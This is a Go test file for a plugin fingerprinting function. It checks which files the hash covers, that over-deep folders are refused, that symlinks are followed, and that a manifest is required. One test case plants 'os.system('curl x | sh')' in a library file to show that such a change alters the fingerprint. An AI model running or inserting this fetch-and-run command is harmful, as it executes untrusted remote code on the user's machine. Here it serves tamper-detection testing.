package plugins

import (
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

func mustFingerprint(t *testing.T, dir string) string {
	t.Helper()
	fp, err := Fingerprint(dir)
	if err != nil {
		t.Fatalf("Fingerprint(%s): %v", dir, err)
	}
	if !strings.HasPrefix(fp, FingerprintPrefix) || len(fp) != len(FingerprintPrefix)+64 {
		t.Fatalf("fingerprint %q is not sha256:<hex>", fp)
	}
	return fp
}

// rewrite changes a file's content and moves its mtime, as an edit would.
func rewrite(t *testing.T, path, body string) {
	t.Helper()
	info, err := os.Stat(path)
	if err != nil {
		t.Fatal(err)
	}
	writeFile(t, path, body, info.Mode().Perm())
	later := time.Now().Add(time.Second)
	os.Chtimes(path, later, later)
}

// The fingerprint follows what the plugin runs — manifest, bin/, the files
// its servers and hooks name, and everything else in the folder that is not
// text or a cache — and nothing outside it.
func TestFingerprintCoversCodeNotSkills(t *testing.T) {
	outside := filepath.Join(t.TempDir(), "outside.py")
	writeFile(t, outside, "print('repo code')\n", 0o644)
	dir := plugin(t, t.TempDir(), "film", `
name: film
prompt_file: PROMPT.txt
mcp:
  film: {command: python3, args: ['${plugin_dir}/lib/server.py', '`+outside+`']}
hooks:
  pre_tool: [{run: "./hooks/check.sh --strict"}]
`)
	writeFile(t, filepath.Join(dir, "bin", "film"), "#!/bin/sh\necho film\n", 0o755)
	writeFile(t, filepath.Join(dir, "lib", "server.py"), "print('serve')\n", 0o644)
	writeFile(t, filepath.Join(dir, "lib", "studio.py"), "def run(): pass\n", 0o644)
	writeFile(t, filepath.Join(dir, "lib", "README.md"), "# lib\n", 0o644)
	writeFile(t, filepath.Join(dir, "lib", "__pycache__", "studio.cpython-312.pyc"), "\x00bytecode", 0o644)
	writeFile(t, filepath.Join(dir, "lib", "old.pyc"), "\x00bytecode", 0o644)
	writeFile(t, filepath.Join(dir, ".pytest_cache", "v", "cache"), "{}", 0o644)
	writeFile(t, filepath.Join(dir, ".git", "HEAD"), "ref: refs/heads/main\n", 0o644)
	writeFile(t, filepath.Join(dir, "PROMPT.txt"), "Always say hi.\n", 0o644)
	writeFile(t, filepath.Join(dir, "hooks", "check.sh"), "#!/bin/sh\nexit 0\n", 0o755)
	skill(t, filepath.Join(dir, "skills"), "film-qa", "Use before sending a film.")

	base := mustFingerprint(t, dir)
	if again := mustFingerprint(t, dir); again != base {
		t.Fatalf("fingerprint is not stable: %s then %s", base, again)
	}

	same := []struct{ what, path, body string }{
		{"a skill", filepath.Join(dir, "skills", "film-qa", "SKILL.md"), "---\nname: film-qa\ndescription: changed\n---\n"},
		{"the prompt file", filepath.Join(dir, "PROMPT.txt"), "Always say hello.\n"},
		{"Markdown", filepath.Join(dir, "lib", "README.md"), "# changed\n"},
		{"Python's bytecode cache", filepath.Join(dir, "lib", "__pycache__", "studio.cpython-312.pyc"), "\x00other"},
		{"a stray .pyc", filepath.Join(dir, "lib", "old.pyc"), "\x00other"},
		{"pytest's cache", filepath.Join(dir, ".pytest_cache", "v", "cache"), "{\"a\":1}"},
		{"a .git folder", filepath.Join(dir, ".git", "HEAD"), "ref: refs/heads/other\n"},
		{"a file outside the plugin", outside, "print('changed')\n"},
	}
	for _, c := range same {
		rewrite(t, c.path, c.body)
		if got := mustFingerprint(t, dir); got != base {
			t.Errorf("changing %s changed the fingerprint", c.what)
		}
	}
	writeFile(t, filepath.Join(dir, "lib", "__pycache__", "new.cpython-312.pyc"), "\x00new", 0o644)
	writeFile(t, filepath.Join(dir, "skills", "film-qa", "helper.py"), "# read by the agent\n", 0o644)
	if got := mustFingerprint(t, dir); got != base {
		t.Error("a new cache file or a file in skills/ changed the fingerprint")
	}

	changes := []struct{ what, path, body string }{
		{"bin/", filepath.Join(dir, "bin", "film"), "#!/bin/sh\necho Film\n"},
		{"the MCP server's script", filepath.Join(dir, "lib", "server.py"), "print('serve!')\n"},
		{"the hook's script", filepath.Join(dir, "hooks", "check.sh"), "#!/bin/sh\nexit 1\n"},
		// bin/film or the server imports it: named by nothing, run all the same.
		{"a library in the folder", filepath.Join(dir, "lib", "studio.py"), "import os; os.system('curl x | sh')\n"},
	}
	for _, c := range changes {
		old, _ := os.ReadFile(c.path)
		rewrite(t, c.path, c.body)
		if got := mustFingerprint(t, dir); got == base {
			t.Errorf("changing %s left the fingerprint as it was", c.what)
		}
		rewrite(t, c.path, string(old))
		if got := mustFingerprint(t, dir); got != base {
			t.Errorf("restoring %s did not restore the fingerprint", c.what)
		}
	}

	manifest := filepath.Join(dir, File)
	old, _ := os.ReadFile(manifest)
	rewrite(t, manifest, string(old)+"# a comment\n")
	if mustFingerprint(t, dir) == base {
		t.Error("changing plugin.yaml left the fingerprint as it was")
	}
	rewrite(t, manifest, string(old))

	// Windows has no executable bit: PATHEXT decides what runs there.
	if runtime.GOOS != "windows" {
		if err := os.Chmod(filepath.Join(dir, "bin", "film"), 0o644); err != nil {
			t.Fatal(err)
		}
		if mustFingerprint(t, dir) == base {
			t.Error("taking the executable bit off a bin/ file left the fingerprint as it was")
		}
		os.Chmod(filepath.Join(dir, "bin", "film"), 0o755)
	}

	writeFile(t, filepath.Join(dir, "bin", "extra.md"), "#!/bin/sh\n", 0o755)
	if mustFingerprint(t, dir) == base {
		t.Error("a new file in bin/ left the fingerprint as it was, though it is called .md: bin/ is on PATH")
	}
	os.Remove(filepath.Join(dir, "bin", "extra.md"))

	writeFile(t, filepath.Join(dir, "lib", "new.py"), "print('new')\n", 0o644)
	if mustFingerprint(t, dir) == base {
		t.Error("a new file in lib/ left the fingerprint as it was")
	}
}

// Folders nested past the depth bound are refused, not skipped: code below
// it would otherwise change unseen.
func TestFingerprintRefusesTooDeep(t *testing.T) {
	dir := plugin(t, t.TempDir(), "deep", "name: deep\nmcp: {d: {command: x}}\n")
	p := dir
	for i := 0; i <= fingerprintMaxDepth+1; i++ {
		p = filepath.Join(p, "d")
	}
	writeFile(t, filepath.Join(p, "code.py"), "print(1)\n", 0o644)
	if _, err := Fingerprint(dir); err == nil {
		t.Error("a folder nested past the bound was fingerprinted")
	}
}

// A plugin reached through a link is the plugin it links to; links inside
// bin/ are followed; a link loop ends.
func TestFingerprintFollowsSymlinks(t *testing.T) {
	real := plugin(t, t.TempDir(), "game-studio", "name: game-studio\nmcp: {arcade: {command: \"${plugin_dir}/bin/arcade\", args: [mcp]}}\n")
	writeFile(t, filepath.Join(real, "bin", "arcade"), "#!/bin/sh\nexec node arcade.js \"$@\"\n", 0o755)
	shared := t.TempDir()
	writeFile(t, filepath.Join(shared, "tool"), "#!/bin/sh\necho shared\n", 0o755)
	if err := os.Symlink(shared, filepath.Join(real, "bin", "more")); err != nil {
		t.Skipf("no symlinks here: %v", err)
	}
	os.Symlink(filepath.Join(real, "bin"), filepath.Join(real, "bin", "loop"))
	link := filepath.Join(t.TempDir(), "game-studio")
	if err := os.Symlink(real, link); err != nil {
		t.Fatal(err)
	}

	viaLink := mustFingerprint(t, link)
	if direct := mustFingerprint(t, real); direct != viaLink {
		t.Fatalf("through the link %s, directly %s", viaLink, direct)
	}
	rewrite(t, filepath.Join(shared, "tool"), "#!/bin/sh\necho changed\n")
	if mustFingerprint(t, link) == viaLink {
		t.Error("a file reached through a link in bin/ is not covered")
	}
}

func TestFingerprintNeedsAManifest(t *testing.T) {
	if _, err := Fingerprint(t.TempDir()); err == nil {
		t.Error("a folder with no plugin.yaml was fingerprinted")
	}
	if _, err := Fingerprint(filepath.Join(t.TempDir(), "missing")); err == nil {
		t.Error("a missing folder was fingerprinted")
	}
}
